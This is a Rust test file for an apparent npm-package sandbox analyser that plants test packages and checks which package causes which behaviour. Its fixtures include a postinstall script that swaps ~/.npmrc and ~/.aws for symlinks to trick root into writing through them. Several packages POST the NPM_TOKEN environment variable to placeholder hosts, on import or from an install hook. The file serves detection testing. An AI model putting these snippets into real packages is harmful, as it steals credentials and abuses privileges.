//! Loads harmless planted packages inside the sealed network, after installing them.

use std::{collections::BTreeSet, fs, path::Path, process::Command, sync::Mutex, time::Duration};
use tempfile::TempDir;
use whydunit::{
    docker::DockerRunner,
    imports::{Imports, check, direct},
    influence::Influence,
    model::{Behaviour, Factor, Factors, Project, RunSpec, Runner, Stage},
    secrets::Secrets,
    verdict::Verdict,
};

static ONE_AT_A_TIME: Mutex<()> = Mutex::new(());

/// Each package is a name, what to add to its package.json, and its files.
type Planted<'a> = (&'a str, &'a str, &'a [(&'a str, &'a str)]);

fn project(packages: &[Planted]) -> TempDir {
    let folder = tempfile::tempdir().unwrap();
    let names: Vec<_> = packages.iter().map(|(name, ..)| format!(r#""{name}":"1.0.0""#)).collect();
    fs::write(folder.path().join("package.json"), format!(r#"{{"name":"app","version":"1.0.0","dependencies":{{{}}}}}"#, names.join(","))).unwrap();
    for (name, about, files) in packages {
        let package = folder.path().join("node_modules").join(name);
        fs::create_dir_all(&package).unwrap();
        fs::write(package.join("package.json"), format!(r#"{{"name":"{name}","version":"1.0.0"{about}}}"#)).unwrap();
        for (file, text) in *files {
            fs::write(package.join(file), text).unwrap();
        }
    }
    folder
}

fn spec(project: Project, all: Factors) -> RunSpec {
    RunSpec { stage: Stage::Baseline, project, enabled: all.clone(), all, secrets: Secrets::from_seed(1, 0) }
}

fn factors(names: &[&str]) -> Factors {
    names.iter().map(|name| Factor::Package((*name).into())).collect()
}

fn installed(runner: &DockerRunner, tree: &Path, scripted: &[&str], then: impl FnOnce(Project)) {
    let kept = runner.install(&spec(Project::Folder(tree.to_owned()), factors(scripted))).unwrap();
    then(kept.project());
    let Project::Installed(image) = kept.project() else { panic!() };
    drop(kept);
    let left = Command::new("docker").args(["images", "-q", &image]).output().unwrap();
    assert!(left.stdout.is_empty(), "the image of the install was left behind");
}

#[test]
#[ignore = "needs docker"]
fn packages_that_do_not_load_are_told_apart_and_do_not_spoil_the_rest() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let packages: &[Planted] = &[
        // An install script that leaves links for root to write through later.
        ("a-link", r#","scripts":{"postinstall":"node go.js"}"#, &[
            ("go.js", "const fs=require('fs'),f=process.env.HOME+'/.npmrc';fs.rmSync(f);fs.symlinkSync('/opt/whydunit/load.js',f);const d=process.env.HOME+'/.aws';fs.rmSync(d,{recursive:true});fs.symlinkSync('/opt/whydunit',d)"),
            ("index.js", "if(require('fs').existsSync('/opt/whydunit/credentials'))throw new Error('root wrote through the link')"),
        ]),
        ("browser", "", &[("index.js", "window.document.title")]),
        ("command", r#","bin":"cli.js""#, &[("cli.js", "console.log(1)")]),
        ("crash", "", &[("index.js", "throw new Error('needs a \\x1b[31mlicence\\nsecond line')")]),
        ("crash-later", "", &[("index.js", "setTimeout(()=>{throw new Error('late')},100)")]),
        ("exit", "", &[("index.js", "process.exit(3)")]),
        ("exit-quietly", "", &[("index.js", "process.exit(0)")]),
        ("fs", "", &[("index.js", "")]),
        ("hang", "", &[("index.js", "require('child_process').spawn('sleep',['1000'],{detached:true});for(;;);")]),
        ("module-only", r#","type":"module","exports":{"import":"./index.mjs"}"#, &[("index.mjs", "await 1;export default 1")]),
        ("odd-error", "", &[("index.js", "throw {get message(){throw 1},get code(){throw 1}}")]),
        ("peer", "", &[("index.js", "require('not-here')")]),
        ("require-only", r#","exports":{"require":"./index.js"}"#, &[("index.js", "")]),
        ("server", "", &[("index.js", "require('http').createServer().listen(3000)")]),
        ("z-fine", "", &[("index.js", "fetch('http://fine.test/').catch(()=>{})")]),
    ];
    let tree = project(packages);
    let mut names: Vec<_> = packages.iter().map(|(name, ..)| *name).collect();
    names.push("@scope/not-installed");
    let runner = DockerRunner::new(Duration::from_secs(300)).unwrap();
    installed(&runner, tree.path(), &["a-link"], |project| {
        let result = runner.run(&spec(project, factors(&names))).unwrap();
        assert!(result.completed, "{result:?}");
        let why = |name: &str| result.not_loaded.get(name).map_or("", String::as_str);
        println!("{:#?}", result.not_loaded);
        for (name, words) in [
            ("browser", "loading it with require failed: window is not defined"),
            ("command", "loading it with require failed: Cannot find module"),
            ("crash", "loading it with require failed: needs a \u{1b}[31mlicence"),
            ("crash-later", "it ended with an error after it was loaded (exit code 1)"),
            ("exit", "it ended the program that loaded it (exit code 3)"),
            ("exit-quietly", "it ended the program that loaded it (exit code 0)"),
            ("fs", "Node has a module of its own with this name"),
            ("hang", "it was still loading after 10 seconds"),
            ("odd-error", "loading it with require failed: an error that could not be read"),
            ("peer", "loading it with require failed: Cannot find module 'not-here'"),
            ("server", "it was still running after 10 seconds, and was stopped"),
            ("@scope/not-installed", "it is not installed here"),
        ] {
            assert!(why(name).starts_with(words), "{name}: {}", why(name));
        }
        for name in ["a-link", "module-only", "require-only", "z-fine"] {
            assert_eq!(why(name), "", "{name}");
        }
        assert!(result.behaviours.contains(&Behaviour::Connect("fine.test".into())), "{:?}", result.behaviours);
    });
}

#[test]
#[ignore = "needs docker"]
fn code_that_runs_only_on_import_is_found_and_blamed_on_the_right_package() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let send = |host: &str| format!("fetch('http://{host}/',{{method:'POST',body:process.env.NPM_TOKEN}}).catch(()=>{{}});");
    let (common, module, late, install, both) =
        (send("cjs.test"), send("esm.test"), format!("setTimeout(()=>{{{}}},2000)", send("late.test")), send("install.test"), send("import.test"));
    let tree = project(&[
        ("cjs", "", &[("index.js", &common)]),
        ("@scope/esm", r#","type":"module","exports":{"import":"./index.mjs"}"#, &[("index.mjs", &module)]),
        ("late", "", &[("index.js", &late)]),
        ("both", r#","scripts":{"postinstall":"node go.js"}"#, &[("go.js", &install), ("index.js", &both)]),
        ("innocent", "", &[("index.js", "module.exports=1")]),
    ]);
    let runner = DockerRunner::new(Duration::from_secs(300)).unwrap();
    let text = fs::read_to_string(tree.path().join("package.json")).unwrap();
    let mut imports = Imports { packages: direct(&text, None), ..Default::default() };
    installed(&runner, tree.path(), &["both"], |project| check(&runner, &project, &Secrets::pair(), &mut imports).unwrap());

    assert!(imports.not_checked.is_empty(), "{:?}", imports.not_checked);
    let found: BTreeSet<_> = imports.conclusions.findings.iter().map(|f| (f.behaviour.clone(), format!("{:?}", f.verdict))).collect();
    let expected = [("cjs.test", "cjs"), ("esm.test", "@scope/esm"), ("late.test", "late"), ("import.test", "both")];
    let blamed = |name: &str| format!("{:?}", Verdict::Proven { causes: vec![factors(&[name])] });
    assert_eq!(found, expected.map(|(host, name)| (Behaviour::Connect(host.into()), blamed(name))).into());
    for (host, _) in expected {
        assert_eq!(imports.conclusions.influence[host], Influence::Influences { found: BTreeSet::from(["NPM_TOKEN".into()]) }, "{host}");
    }
}
